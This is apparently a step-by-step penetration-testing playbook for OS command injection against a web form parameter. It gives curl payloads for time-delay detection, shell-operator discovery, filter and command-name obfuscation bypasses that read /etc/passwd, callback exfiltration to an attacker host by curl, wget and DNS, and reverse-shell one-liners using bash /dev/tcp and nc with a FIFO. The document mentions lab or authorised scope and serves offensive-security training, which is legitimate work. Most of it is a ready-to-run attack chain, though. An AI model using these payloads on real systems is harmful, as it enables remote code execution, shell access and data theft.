> **Purpose:** command injection is where user input reaches a shell. The application usually builds a string like `ping -c 1 <input>`, so a metacharacter ends the first command and starts yours. The hard part is not the first `id`; it is proving execution when output is hidden and getting past the filter that strips the obvious characters. Test one operator at a time and keep a baseline.

## Detect command injection

### Step 01 — Probe with a time delay

**Priority:** Core · **Run on:** Kali · **Status:** Documented

```bash
curl -sS -w '%{time_total}\n' -o /dev/null -X POST "http://<TARGET_IP>/<PATH>" -d "ip=127.0.0.1;sleep 5"
curl -sS -w '%{time_total}\n' -o /dev/null -X POST "http://<TARGET_IP>/<PATH>" -d "ip=127.0.0.1|sleep 5"
curl -sS -w '%{time_total}\n' -o /dev/null -X POST "http://<TARGET_IP>/<PATH>" -d "ip=127.0.0.1%26sleep%205"
curl -sS -w '%{time_total}\n' -o /dev/null -X POST "http://<TARGET_IP>/<PATH>" -d "ip=127.0.0.1%60sleep%205%60"
```

**Look for:** about five seconds of extra latency over the control request, repeatable.
**Decision:** a delay appears → Step 02 to find the working operator. No delay → try a callback in Step 05 or inspect the source for the shell call.
**Next:** Step 02.
**Common mistake:** measuring a single request. Run the control and the payload twice each; a slow proxy can fake a result.
**Evidence:** the timings for the control and each operator.

### Step 02 — Find the working operator

**Priority:** Core · **Run on:** Kali · **Status:** Documented

```bash
curl -sS -X POST "http://<TARGET_IP>/<PATH>" -d "ip=127.0.0.1;id"
curl -sS -X POST "http://<TARGET_IP>/<PATH>" -d "ip=127.0.0.1%3Bid"
curl -sS -X POST "http://<TARGET_IP>/<PATH>" -d "ip=127.0.0.1%7Cid"
curl -sS -X POST "http://<TARGET_IP>/<PATH>" -d "ip=127.0.0.1%26%26id"
curl -sS -X POST "http://<TARGET_IP>/<PATH>" -d "ip=127.0.0.1%24(id)"
curl -sS -X POST "http://<TARGET_IP>/<PATH>" -d "ip=127.0.0.1%0aid"
```

**Look for:** `uid=` and `gid=` in the response, or a change in the output that only your command could produce.
**Decision:** output returns → Step 03 for a real shell. The request runs but no output → blind injection; Step 05.
**Next:** Step 03 or Step 05.
**Common mistake:** sending an unencoded `&` in a form body. It separates POST parameters, so the server never sees it as part of the value.
**Evidence:** the operator, the encoded request, and the output.

## Exploit

### Step 03 — Bypass space and character filters

**Priority:** Core · **Run on:** Kali · **Status:** Documented

```bash
curl -sS -X POST "http://<TARGET_IP>/<PATH>" -d "ip=127.0.0.1;cat${IFS}/etc/passwd"
curl -sS -X POST "http://<TARGET_IP>/<PATH>" -d "ip=127.0.0.1;cat%09/etc/passwd"
curl -sS -X POST "http://<TARGET_IP>/<PATH>" -d "ip=127.0.0.1;{cat,/etc/passwd}"
curl -sS -X POST "http://<TARGET_IP>/<PATH>" -d "ip=127.0.0.1;cat</etc/passwd"
curl -sS -X POST "http://<TARGET_IP>/<PATH>" -d "ip=127.0.0.1;c\at /etc/passwd"
```

**Look for:** file contents despite a filter that removes plain spaces.
**Decision:** a bypass works → Step 04 to reach a shell. Every variant is stripped → identify which character is blocked by testing one at a time.
**Next:** Step 04.
**Common mistake:** assuming `${IFS}` is expanded when the value is single-quoted in the application. Test tab (`%09`), `$IFS`, and brace expansion separately.
**Evidence:** the blocked character, the bypass, and the resulting output.

### Step 04 — Obfuscate blocked commands

**Priority:** Conditional · **Run on:** Kali · **Status:** Documented

```bash
curl -sS -X POST "http://<TARGET_IP>/<PATH>" -d "ip=127.0.0.1;wh\oami"
curl -sS -X POST "http://<TARGET_IP>/<PATH>" -d "ip=127.0.0.1;who\$@ami"
curl -sS -X POST "http://<TARGET_IP>/<PATH>" -d "ip=127.0.0.1;echo d2hvYW1p|base64 -d|sh"
curl -sS -X POST "http://<TARGET_IP>/<PATH>" -d "ip=127.0.0.1;/???/??/???ami"
curl -sS -X POST "http://<TARGET_IP>/<PATH>" -d "ip=127.0.0.1;a=who;b=ami;\$a\$b"
```

**Look for:** the blocked command still executes — `www-data`, `uid=`, or file contents.
**Decision:** a variant works → Step 06. Nothing works → the filter may block the operator itself; go back to Step 02 with the remaining operators.
**Next:** Step 06.
**Common mistake:** using quote-splitting inside a context that is already quoted. `who"a"mi` fails if the whole value is single-quoted; check how the application wraps it.
**Evidence:** the exact obfuscation and the output it produced.

### Step 05 — Exfiltrate when output is blind

**Priority:** Conditional · **Run on:** Kali · **Status:** Documented

**Prerequisites:** the target can reach your host over the chosen protocol. This sends data out of the target; use a lab target or an authorised scope.

```bash
python3 -m http.server 80
curl -sS -X POST "http://<TARGET_IP>/<PATH>" -d "ip=127.0.0.1;curl http://<ATTACKER_IP>/probe"
curl -sS -X POST "http://<TARGET_IP>/<PATH>" -d "ip=127.0.0.1;wget -qO- http://<ATTACKER_IP>/probe"
curl -sS -X POST "http://<TARGET_IP>/<PATH>" -d "ip=127.0.0.1;nslookup <KEYWORD>.<ATTACKER_IP>"
curl -sS -X POST "http://<TARGET_IP>/<PATH>" -d "ip=127.0.0.1;ping -c 1 <ATTACKER_IP>"
```

**Look for:** a hit in the HTTP log or a DNS query, which proves the command ran even with no response body.
**Decision:** the callback arrives → Step 06. No callback → outbound traffic is filtered; fall back to time-based extraction.
**Next:** Step 06.
**Common mistake:** using a hostname that does not resolve from the target. Use the IP and a port you have confirmed open.
**Evidence:** the listener log with the timestamp and the request line.

### Step 06 — Get an interactive shell

**Priority:** Advanced · **Run on:** Kali · **Status:** Documented

**Prerequisites:** confirmed command execution and a reachable port on your host. Use a harmless command first.

```bash
nc -lvnp <LOCAL_PORT>
curl -sS -X POST "http://<TARGET_IP>/<PATH>" -d "ip=127.0.0.1;bash -c 'bash -i >& /dev/tcp/<ATTACKER_IP>/<LOCAL_PORT> 0>&1'"
curl -sS -X POST "http://<TARGET_IP>/<PATH>" -d "ip=127.0.0.1;rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|sh -i 2>&1|nc <ATTACKER_IP> <LOCAL_PORT> >/tmp/f"
```

**Look for:** a connection on your listener and a prompt.
**Decision:** a shell arrives → stabilise it and enumerate. Only blind execution → keep using the callback channel and read files with `curl` exfiltration.
**Next:** Linux privilege escalation.
**Evidence:** the payload, the listener output, and `id`.

## Decision tree

| Finding | Do this | Do not |
| --- | --- | --- |
| Delay only on the injected request | Find the operator (Step 02) | Trust one slow response |
| `uid=` in the response | Get a shell (Step 06) | Stop at `id` |
| Spaces stripped | `${IFS}`, tab, braces (Step 03) | Retry the same payload |
| Command name blocked | Obfuscate it (Step 04) | Assume the filter is unbreakable |
| Blind execution | Callback (Step 05) | Guess output |
| Outbound blocked | Time-based extraction | Give up on execution |

## Troubleshooting

| Symptom | Cause | Fix |
| --- | --- | --- |
| `&` breaks the request | It separates POST fields | URL-encode as `%26` |
| Payload reflected, not run | Input is echoed, not executed | Test another parameter |
| `sleep` never delays | Operator wrong or filtered | Try all six operators |
| Command runs but no output | Blind injection | Use a callback or timing |
| Shell connects then closes | Payload needs a TTY or quoting is wrong | Use a different reverse shell |
| Filter removes `${IFS}` | Brace expansion is filtered too | Use tab encoding |

## Evidence

- The vulnerable parameter, the operator, and the exact request.
- The filter behaviour you discovered and the bypass that worked.
- The command output or the callback proving execution.
- The shell and its user context.
- Any file written or service changed, and its cleanup.

## References

- `man bash`, `man curl`, `man nc`.
- OWASP command injection: <https://owasp.org/www-community/attacks/Command_Injection>
- PortSwigger OS command injection: <https://portswigger.net/web-security/os-command-injection>

## Verification note

Commands were adapted from the private lotus-vault field notes and checked against the locally installed `bash`, `curl` and `nc`. No target was contacted, so every step is **Documented**. Shell expansion and filter behaviour are environment dependent; Steps 05–06 are **Conditional** or **Advanced** and send traffic out of the target.
